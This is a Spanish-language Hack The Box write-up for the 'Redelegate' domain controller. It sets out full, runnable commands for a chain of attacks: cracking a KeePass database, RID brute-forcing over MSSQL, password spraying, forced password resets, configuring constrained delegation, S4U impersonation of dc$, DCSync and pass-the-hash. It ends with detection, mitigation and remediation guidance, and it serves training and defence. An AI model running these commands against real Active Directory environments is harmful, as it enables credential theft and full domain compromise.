---
title: "HTB — Redelegate"
date: 2026-12-19 22:00:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, active-directory, hard, ftp, keepass, password-pattern, mssql, rid-brute, password-spray, bloodhound, forcechangepassword, genericall, seenabledelegationprivilege, constrained-delegation, s4u, bloodyad, dcsync, secretsdump]
logo: logo.png
image:
  path: banner.png
  alt: "Redelegate — Hack The Box"
description: "Un DC con FTP anónimo: una base de KeePass que cae con el patrón de contraseña que la propia empresa critica en su agenda de formación, un invitado de MSSQL que enumera el dominio, un spray, un reset de contraseña y un privilegio poco común, SeEnableDelegationPrivilege, para montarnos nuestra propia delegación restringida hacia el DC."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box (máquina de VulnLab) |
| SO | Windows Server 2022 (controlador de dominio `DC`, dominio `redelegate.vl`) |
| Dificultad | Hard |
| IP | `<IP_REDELEGATE>` |
| Técnicas | FTP anónimo · KeePass (`keepass2john` + lista de candidatas por patrón) · Login SQL local de MSSQL · RID brute por MSSQL · Password spray · BloodHound · ForceChangePassword · GenericAll sobre cuenta de equipo · SeEnableDelegationPrivilege · Delegación restringida con transición de protocolo (S4U2Self + S4U2Proxy) · DCSync · Pass-the-hash |

Redelegate es una máquina de **pensar con poco**. Ninguno de sus pasos es técnicamente difícil salvo el último, pero hay que leer bien cada pista.

Un **FTP anónimo** en el DC deja tres archivos: una auditoría, una agenda de formación y una base **KeePass** (`Shared.kdbx`). La agenda incluye una charla titulada *Why "SeasonYear!" is not a good password*… y la maestra de la base es justo eso: `Estación + Año + !`. La base trae credenciales de aplicaciones, entre ellas un **login SQL** (`SQLGuest`). No es sysadmin, pero un login cualquiera de MSSQL en un DC puede **resolver SIDs del dominio**, así que con `nxc mssql --rid-brute` sacamos la lista de usuarios. Un **spray** con la misma contraseña de la base da `Marie.Curie`.

BloodHound: Marie está en **HelpDesk**, que puede **cambiar la contraseña** de varios usuarios. Elegimos `Helen.Frost`, que entra por WinRM y tiene un privilegio raro: **SeEnableDelegationPrivilege**, el que permite marcar cuentas como "de confianza para delegación". Helen además está en **IT**, que tiene **GenericAll sobre la cuenta de equipo `FS01$`**. Juntando las dos cosas, convertimos `FS01$` en una cuenta con **delegación restringida y transición de protocolo** hacia `ldap/dc.redelegate.vl`, pedimos un ticket **suplantando a `dc$`** con S4U, y con ese ticket hacemos **DCSync**.

> [!note] Cadena de ataque
> nmap (DC + 21 FTP + 80 + 1433 + 5985) → FTP anónimo: `CyberAudit.txt`, `TrainingAgenda.txt`, `Shared.kdbx` → agenda: "SeasonYear!" → `keepass2john` + lista de candidatas → maestra → `keepassxc-cli export` → `SQLGuest` → `nxc mssql --local-auth --rid-brute` → usuarios del dominio → spray de la maestra → `Marie.Curie` → BloodHound: HelpDesk → ForceChangePassword `Helen.Frost` → bloodyAD `set password` → evil-winrm (user) → `whoami /priv`: SeEnableDelegationPrivilege → BloodHound: IT → GenericAll `FS01$` → reset de `FS01$` → `TRUSTED_TO_AUTH_FOR_DELEGATION` + `msDS-AllowedToDelegateTo = ldap/dc.redelegate.vl` → `impacket-getST -impersonate dc$` → `impacket-secretsdump -k` (DCSync) → evil-winrm `-H` como Administrator (root).

## Reconocimiento

```bash
mkdir -p ~/cpts-exam/redelegate && cd ~/cpts-exam/redelegate
export IP=<IP_REDELEGATE>
nmap -p- --min-rate 3000 -T4 -Pn $IP -oN allports.txt
```

```text
PORT      STATE SERVICE
21/tcp    open  ftp
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
47001/tcp open  winrm
...
```

Un controlador de dominio con dos extras: **FTP (21)** y **web (80)**. Lo primero que se prueba en un FTP es el acceso anónimo, y `nmap -sC` ya lo confirma:

```bash
nmap -sCV -Pn -p21,53,80,88,135,139,389,445,3389,5985 $IP -oN detail.txt
```

```text
21/tcp   open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| 10-20-24  12:11AM                  434 CyberAudit.txt
| 10-20-24  04:14AM                 2622 Shared.kdbx
|_10-20-24  12:26AM                  580 TrainingAgenda.txt
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: redelegate.vl, Site: Default-First-Site-Name)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   NetBIOS_Domain_Name: REDELEGATE
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: redelegate.vl
|   DNS_Computer_Name: dc.redelegate.vl
|   Product_Version: 10.0.20348
...
|_clock-skew: mean: -1m37s, deviation: 0s, median: -1m37s
```

Dominio `redelegate.vl`, DC `dc.redelegate.vl`. El 80 es la página por defecto de IIS.

```bash
echo "$IP dc.redelegate.vl redelegate.vl" | sudo tee -a /etc/hosts
```

## FTP anónimo

El cliente `ftp` interactivo se cerró por inactividad a mitad de la sesión (`421 Service not available, remote server has closed connection`). Más cómodo: bajarlo todo de golpe con `wget`, que además transfiere en **binario** y no corrompe el `.kdbx`:

```bash
wget -r -nH ftp://anonymous:@$IP/
cat CyberAudit.txt TrainingAgenda.txt
```

```text
OCTOBER 2024 AUDIT FINDINGS

[!] CyberSecurity Audit findings:

1) Weak User Passwords
2) Excessive Privilege assigned to users
3) Unused Active Directory objects
4) Dangerous Active Directory ACLs

[*] Remediation steps:

1) Prompt users to change their passwords: DONE
2) Check privileges for all users and remove high privileges: DONE
3) Remove unused objects in the domain: IN PROGRESS
4) Recheck ACLs: IN PROGRESS
```

```text
EMPLOYEE CYBER AWARENESS TRAINING AGENDA (OCTOBER 2024)
...
Friday 18th October | 11.30 - 13.30 - 7 attendees
"Weak Passwords" - Why "SeasonYear!" is not a good password
...
```

Dos pistas:

- La auditoría habla de **contraseñas débiles** y de **ACLs peligrosas** que siguen "en progreso". Ya sabemos qué tipo de máquina es.
- A la charla sobre contraseñas débiles fueron **7 personas** de unas 50. El patrón que critica es **`SeasonYear!`**, y la fecha es **octubre de 2024**.

> [!warning] `$IP` vive en una sola terminal
> El primer `wget` dio `ftp://anonymous:@/: Invalid host name` porque esa ventana era nueva y `$IP` estaba vacío. Durante una máquina conviene añadir el `export` al `~/.zshrc`.

## KeePass: la maestra con el patrón de la agenda

En vez de lanzar rockyou, probamos el patrón: estaciones (en inglés, y "Autumn" y "Fall" para otoño) + 2024 + `!`:

```bash
for s in Spring Summer Autumn Fall Winter October; do echo "${s}2024!"; done > pw.txt
keepass2john Shared.kdbx > kdbx.hash
john --wordlist=pw.txt kdbx.hash
```

```text
<PASS_KDBX>        (Shared)
1g 0:00:00:00 DONE (2026-12-19 21:43) 1.136g/s 6.818p/s 6.818c/s 6.818C/s
Session completed.
```

Cae en menos de un segundo. La maestra sigue el patrón `SeasonYear!` (estación de octubre + 2024 + `!`). Exportamos el contenido:

```bash
keepassxc-cli export --format csv Shared.kdbx
```

```text
"Group","Title","Username","Password","URL","Notes",...
"Shared/IT","FTP","FTPUser","<PASS_FTP>","","Deprecated",...
"Shared/IT","FS01 Admin","Administrator","<PASS_FS01_ADMIN>","","",...
"Shared/IT","WEB01","WordPress Panel","<PASS_WP>","","",...
"Shared/IT","SQL Guest Access","SQLGuest","<PASS_SQLGUEST>","","",...
"Shared/HelpDesk","KeyFob Combination","","<KEYFOB>","","",...
"Shared/Finance","Timesheet Manager","Timesheet","<PASS_TIMESHEET>","","",...
"Shared/Finance","Payrol App","Payroll","<PASS_PAYROLL>","","",...
```

Siete entradas, ninguna con pinta de cuenta de dominio. La que tiene un servicio que podemos comprobar es **SQL Guest Access**.

## MSSQL: un invitado que enumera el dominio

El 1433 no salió en el primer barrido rápido, pero está abierto:

```bash
nmap -Pn -p1433 $IP
nxc mssql $IP -u SQLGuest -p '<PASS_SQLGUEST>' --local-auth
```

```text
1433/tcp open  ms-sql-s

MSSQL  <IP_REDELEGATE>  1433  DC  [*] Windows Server 2022 Build 20348 (name:DC) (domain:redelegate.vl) (EncryptionReq:False)
MSSQL  <IP_REDELEGATE>  1433  DC  [+] DC\SQLGuest:<PASS_SQLGUEST>
```

`--local-auth` porque es un **login de SQL Server**, no una cuenta de Windows. Dentro no hay mucho:

```bash
impacket-mssqlclient 'SQLGuest:<PASS_SQLGUEST>@'$IP
```

```text
SQL (SQLGuest  guest@master)> select name from sys.databases;
name
------
master
tempdb
model
msdb
SQL (SQLGuest  guest@master)> select SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
-   -
0   0
```

Solo las bases del sistema y sin sysadmin. Pero un SQL Server **unido a un dominio** resuelve nombres y SIDs de AD para cualquier login: con `SUSER_SID('REDELEGATE\Domain Admins')` sacamos el SID del dominio y con `SUSER_SNAME(<SID>-<RID>)` vamos probando RIDs. NetExec lo automatiza:

```bash
nxc mssql $IP -u SQLGuest -p '<PASS_SQLGUEST>' --local-auth --rid-brute 5000
```

```text
MSSQL  <IP_REDELEGATE>  1433  DC  500: WIN-Q13O908QBPG\Administrator
MSSQL  <IP_REDELEGATE>  1433  DC  502: REDELEGATE\krbtgt
MSSQL  <IP_REDELEGATE>  1433  DC  512: REDELEGATE\Domain Admins
...
MSSQL  <IP_REDELEGATE>  1433  DC  1002: REDELEGATE\DC$
MSSQL  <IP_REDELEGATE>  1433  DC  1103: REDELEGATE\FS01$
MSSQL  <IP_REDELEGATE>  1433  DC  1104: REDELEGATE\Christine.Flanders
MSSQL  <IP_REDELEGATE>  1433  DC  1105: REDELEGATE\Marie.Curie
MSSQL  <IP_REDELEGATE>  1433  DC  1106: REDELEGATE\Helen.Frost
MSSQL  <IP_REDELEGATE>  1433  DC  1107: REDELEGATE\Michael.Pontiac
MSSQL  <IP_REDELEGATE>  1433  DC  1108: REDELEGATE\Mallory.Roberts
MSSQL  <IP_REDELEGATE>  1433  DC  1109: REDELEGATE\James.Dinkleberg
MSSQL  <IP_REDELEGATE>  1433  DC  1112: REDELEGATE\Helpdesk
MSSQL  <IP_REDELEGATE>  1433  DC  1113: REDELEGATE\IT
MSSQL  <IP_REDELEGATE>  1433  DC  1114: REDELEGATE\Finance
MSSQL  <IP_REDELEGATE>  1433  DC  1117: REDELEGATE\Ryan.Cooper
MSSQL  <IP_REDELEGATE>  1433  DC  1119: REDELEGATE\sql_svc
```

Ocho usuarios, una cuenta de equipo además del DC (**`FS01$`**, el "FS01" de la base de KeePass) y los grupos HelpDesk, IT y Finance.

## Password spray: Marie.Curie

Si la empresa usaba `SeasonYear!` para la base compartida y solo 7 personas fueron a la charla, seguro que algún usuario también lo usa. **Una sola contraseña** por usuario, así que no hay riesgo de bloquear cuentas:

```bash
cat > dusers.txt <<'EOF'
Christine.Flanders
Marie.Curie
Helen.Frost
Michael.Pontiac
Mallory.Roberts
James.Dinkleberg
Ryan.Cooper
sql_svc
EOF
nxc smb $IP -u dusers.txt -p '<PASS_KDBX>' --continue-on-success
```

```text
SMB  <IP_REDELEGATE>  445  DC  [-] redelegate.vl\Christine.Flanders:<PASS_KDBX> STATUS_LOGON_FAILURE
SMB  <IP_REDELEGATE>  445  DC  [+] redelegate.vl\Marie.Curie:<PASS_KDBX>
SMB  <IP_REDELEGATE>  445  DC  [-] redelegate.vl\Helen.Frost:<PASS_KDBX> STATUS_LOGON_FAILURE
SMB  <IP_REDELEGATE>  445  DC  [-] redelegate.vl\Michael.Pontiac:<PASS_KDBX> STATUS_LOGON_FAILURE
SMB  <IP_REDELEGATE>  445  DC  [-] redelegate.vl\Mallory.Roberts:<PASS_KDBX> STATUS_ACCOUNT_RESTRICTION
SMB  <IP_REDELEGATE>  445  DC  [-] redelegate.vl\James.Dinkleberg:<PASS_KDBX> STATUS_LOGON_FAILURE
SMB  <IP_REDELEGATE>  445  DC  [-] redelegate.vl\Ryan.Cooper:<PASS_KDBX> STATUS_LOGON_FAILURE
SMB  <IP_REDELEGATE>  445  DC  [-] redelegate.vl\sql_svc:<PASS_KDBX> STATUS_LOGON_FAILURE
```

Primera cuenta de dominio: **Marie.Curie**. (`STATUS_ACCOUNT_RESTRICTION` en Mallory.Roberts suele indicar *Protected Users* o restricciones de logon: no es un fallo de contraseña, pero tampoco nos sirve.)

## BloodHound: de Marie a Helen

```bash
sudo ntpdate $IP
bloodhound-ce-python -u Marie.Curie -p '<PASS_KDBX>' -d redelegate.vl -ns $IP -c All --zip
```

Salió un traceback largo (`NetBIOSTimeout` al consultar los grupos locales del DC por SAMR), pero el zip se generó igualmente: con latencia alta, la parte de sesiones/grupos locales a veces falla y el resto de datos de LDAP llega bien.

Marcando a Marie como *Owned* y mirando su **Outbound Object Control**:

![Marie.Curie → HelpDesk → ForceChangePassword sobre seis usuarios](bloodhound-helpdesk.png)

Marie es miembro de **HelpDesk**, que tiene **ForceChangePassword** sobre seis usuarios. De esos, el que interesa es el que pueda **entrar en la máquina**: `Helen.Frost` está en *Remote Management Users* (WinRM).

```bash
bloodyAD --host dc.redelegate.vl -d redelegate.vl -u Marie.Curie -p '<PASS_KDBX>' set password Helen.Frost '<NEW_PASS>'
```

```text
[+] Password changed successfully!
```

```bash
nxc winrm $IP -u Helen.Frost -p '<NEW_PASS>'
evil-winrm -i $IP -u Helen.Frost -p '<NEW_PASS>'
```

```text
*Evil-WinRM* PS C:\Users\Helen.Frost\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                                                    State
============================= ============================================================== =======
SeMachineAccountPrivilege     Add workstations to domain                                     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                                       Enabled
SeEnableDelegationPrivilege   Enable computer and user accounts to be trusted for delegation Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set                                 Enabled
```

La flag de usuario está en el escritorio de Helen. Y en `whoami /priv` aparece el nombre de la máquina: **SeEnableDelegationPrivilege**.

## SeEnableDelegationPrivilege + GenericAll = nuestra propia delegación

### Qué permite ese privilegio

Configurar delegación en AD toca dos cosas de una cuenta:

- el flag **`TRUSTED_TO_AUTH_FOR_DELEGATION`** (o `TRUSTED_FOR_DELEGATION`) en `userAccountControl`, y
- el atributo **`msDS-AllowedToDelegateTo`** (la lista de servicios a los que puede delegar).

Aunque tengas permiso de escritura sobre la cuenta, el DC **solo** deja cambiar esas dos cosas si además tienes **SeEnableDelegationPrivilege** en el DC. Normalmente solo lo tienen los administradores; aquí Helen lo tiene. Nos falta **una cuenta sobre la que podamos escribir** y cuya contraseña conozcamos (para pedir tickets como ella).

> [!tip] ¿Por qué no crear un equipo nuevo?
> Lo habitual sería crear un equipo con la cuota de equipos (`ms-DS-MachineAccountQuota`, por defecto 10), pero aquí está a **0**:
>
> ```bash
> nxc ldap $IP -u Marie.Curie -p '<PASS_KDBX>' -M maq
> ```
>
> Por eso hay que buscar una cuenta existente que controlemos.

### FS01$

En BloodHound, desde Helen:

![Helen.Frost → IT → GenericAll sobre FS01](bloodhound-it-fs01.png)

Helen es miembro de **IT**, que tiene **GenericAll sobre `FS01$`**. Plan:

1. Cambiar la contraseña de `FS01$` (GenericAll lo permite) para poder pedir tickets como ella.
2. Activarle la **delegación restringida con transición de protocolo** hacia `ldap/dc.redelegate.vl` (aquí entra el privilegio).
3. Pedir con **S4U2Self + S4U2Proxy** un ticket para `ldap/dc` **suplantando a `dc$`**.
4. Con un ticket LDAP del DC como el propio DC, **DCSync**.

```bash
bloodyAD --host dc.redelegate.vl -d redelegate.vl -u Helen.Frost -p '<NEW_PASS>' set password 'FS01$' '<NEW_PASS_FS01>'
```

```text
[+] Password changed successfully!
```

```bash
bloodyAD --host dc.redelegate.vl -d redelegate.vl -u Helen.Frost -p '<NEW_PASS>' add uac 'FS01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
bloodyAD --host dc.redelegate.vl -d redelegate.vl -u Helen.Frost -p '<NEW_PASS>' set object 'FS01$' msDS-AllowedToDelegateTo -v 'ldap/dc.redelegate.vl'
```

```text
[+] ['TRUSTED_TO_AUTH_FOR_DELEGATION'] property flags added to FS01$'s userAccountControl
[+] FS01$'s msDS-AllowedToDelegateTo has been updated
```

### S4U: un ticket como dc$

- **S4U2Self**: `FS01$` pide al KDC un ticket **para sí misma** a nombre de cualquier usuario, sin necesitar su contraseña. Como tiene `TRUSTED_TO_AUTH_FOR_DELEGATION`, ese ticket sale **forwardable**.
- **S4U2Proxy**: con ese ticket, `FS01$` pide otro para un servicio de su lista `msDS-AllowedToDelegateTo`, es decir, `ldap/dc.redelegate.vl`, todavía a nombre del usuario suplantado.

Suplantamos a **`dc$`** en vez de a Administrator: las cuentas de administración suelen estar marcadas como *sensibles y no delegables* o en *Protected Users*, y `dc$` tiene igualmente derechos de replicación.

```bash
impacket-getST -spn 'ldap/dc.redelegate.vl' -impersonate 'dc$' 'redelegate.vl/FS01$:<NEW_PASS_FS01>' -dc-ip $IP
```

```text
[*] Getting TGT for user
[*] Impersonating dc$
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in dc$@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache
```

### DCSync

La replicación de directorio (DRSUAPI) se autoriza con el ticket del servicio LDAP/del DC, así que el ticket `ldap/dc` como `dc$` basta:

```bash
export KRB5CCNAME='dc$@ldap_dc.redelegate.vl@REDELEGATE.VL.ccache'
impacket-secretsdump -k -no-pass dc.redelegate.vl -just-dc-user Administrator
```

```text
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:<AES256_ADMIN>
...
```

## Administrator

Aquí NTLM sí está activo, así que pass-the-hash directo:

```bash
evil-winrm -i $IP -u Administrator -H <NT_HASH_ADMIN>
```

```text
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami /priv

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
...
```

Root: la flag está en `C:\Users\Administrator\Desktop`.

## Limpieza

- Quitar la delegación de `FS01$`:

  ```bash
  bloodyAD --host dc.redelegate.vl -d redelegate.vl -u Helen.Frost -p '<NEW_PASS>' remove uac 'FS01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION
  bloodyAD --host dc.redelegate.vl -d redelegate.vl -u Helen.Frost -p '<NEW_PASS>' set object 'FS01$' msDS-AllowedToDelegateTo
  ```

- Las contraseñas de `Helen.Frost` y `FS01$` no se pueden devolver a su valor original: quedan anotadas como cambios hechos durante la prueba (en un pentest real, se avisa al cliente para que las rote).
- En la máquina atacante: los `.ccache`, `kdbx.hash`, los archivos del FTP, el zip de BloodHound y la línea de `/etc/hosts`.

## Lecciones aprendidas

- **"Think dumber":** antes de rockyou, construye una lista con el **patrón** que te den los documentos (estación + año + símbolo, nombre de empresa + año…). Aquí bastaron 6 candidatas.
- **FTP:** si el cliente interactivo se cae, `wget -r -nH ftp://anonymous:@$IP/` baja todo en binario.
- **Un login SQL sin privilegios en un DC sigue siendo útil:** `nxc mssql --local-auth --rid-brute` lista los usuarios del dominio sin tener cuenta de dominio.
- **Reutiliza cada contraseña** que encuentres contra todos los usuarios (una sola por usuario, sin bloqueos).
- **ForceChangePassword:** elige el objetivo que te dé algo (WinRM, más ACLs), no el primero de la lista.
- **`whoami /priv` siempre.** `SeEnableDelegationPrivilege` + escritura sobre una cuenta con SPN (GenericAll/GenericWrite sobre un equipo) = delegación restringida hacia el servicio que quieras del DC.
- **Para DCSync por delegación, suplanta a `dc$`** con SPN `ldap/<dc>`: evita las protecciones de las cuentas administrativas.
- **BloodHound con tracebacks:** si al final dice `Compressing output into ...zip`, el zip sirve.
- **`$IP` en cada terminal nueva** (o en el `~/.zshrc` mientras dure la máquina).

## Cadena de ataque

```text
nmap → dc.redelegate.vl + FTP 21 + IIS 80 + MSSQL 1433 + WinRM 5985
  → FTP anónimo → CyberAudit.txt, TrainingAgenda.txt ("SeasonYear!"), Shared.kdbx
  → keepass2john + lista SeasonYear! → maestra → keepassxc-cli export → SQLGuest
  → nxc mssql --local-auth --rid-brute → usuarios del dominio + FS01$
  → spray de la maestra por SMB → Marie.Curie
  → bloodhound-ce-python → HelpDesk: ForceChangePassword sobre Helen.Frost
  → bloodyAD set password Helen.Frost → evil-winrm (user)
  → whoami /priv: SeEnableDelegationPrivilege
  → BloodHound: IT GenericAll FS01$ → bloodyAD set password FS01$
  → add uac TRUSTED_TO_AUTH_FOR_DELEGATION + msDS-AllowedToDelegateTo ldap/dc.redelegate.vl
  → impacket-getST -spn ldap/dc.redelegate.vl -impersonate dc$ (S4U2Self + S4U2Proxy)
  → impacket-secretsdump -k -no-pass (DCSync) → NT de Administrator
  → evil-winrm -H → Administrator (root)
```

## Visión defensiva

- **Detección:** inicios de sesión FTP anónimos y descargas de `.kdbx`; logins SQL locales seguidos de muchas llamadas a `SUSER_SNAME` (RID brute); muchos fallos de autenticación de usuarios distintos con la misma contraseña en poco tiempo (4625/4771 en ráfaga); cambio de contraseña de un usuario por otro (4724); cambio de contraseña de una cuenta de equipo hecho por un usuario; modificación de `userAccountControl` y de `msDS-AllowedToDelegateTo` (5136, 4742 con `AllowedToDelegateTo` cambiado); peticiones S4U2Self/S4U2Proxy desde una cuenta que nunca delegaba (4769 con *Transited Services*); replicación DRSUAPI desde algo que no es un DC (4662 con los GUID de replicación).
- **Mitigación:** desactivar el FTP anónimo y no publicar bases de contraseñas; contraseñas largas y fuera de patrones previsibles (y una política que bloquee `Estación+Año`); no dejar logins SQL con contraseña en documentos compartidos; revisar los permisos de HelpDesk e IT (ForceChangePassword, GenericAll sobre equipos); retirar **SeEnableDelegationPrivilege** a todo el que no sea administrador de dominio; marcar las cuentas privilegiadas como *Account is sensitive and cannot be delegated* o meterlas en *Protected Users*; vigilar los cambios de delegación.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| FTP anónimo en el DC con una base de contraseñas | Alto | Desactivar el acceso anónimo y el FTP en el DC; mover la base a un gestor con control de acceso |
| Maestra de KeePass y contraseña de usuario con patrón `SeasonYear!` | Alto | Contraseñas largas y únicas; lista de contraseñas prohibidas (Azure AD Password Protection o similar) que incluya estaciones y años |
| Credenciales de aplicaciones en una base compartida (login SQL) | Medio | Rotar todas las entradas; dar a cada equipo solo las credenciales que necesita |
| Login SQL permite enumerar el dominio (RID brute) | Medio | Deshabilitar logins SQL no necesitados; autenticación solo de Windows; no alojar SQL en el DC |
| HelpDesk con ForceChangePassword sobre usuarios con WinRM | Alto | Limitar el reset de contraseñas a usuarios estándar; excluir cuentas con acceso remoto o privilegios |
| Usuario con SeEnableDelegationPrivilege | Crítico | Retirar el privilegio de la GPO de controladores de dominio para todo el que no sea Domain Admin |
| Grupo IT con GenericAll sobre la cuenta de equipo FS01$ | Alto | Revisar y retirar la ACL; aplicar mínimo privilegio sobre objetos de equipo |
| Cuentas privilegiadas suplantables por delegación | Alto | *Sensitive and cannot be delegated* / *Protected Users* para administradores; vigilar cambios en `msDS-AllowedToDelegateTo` |
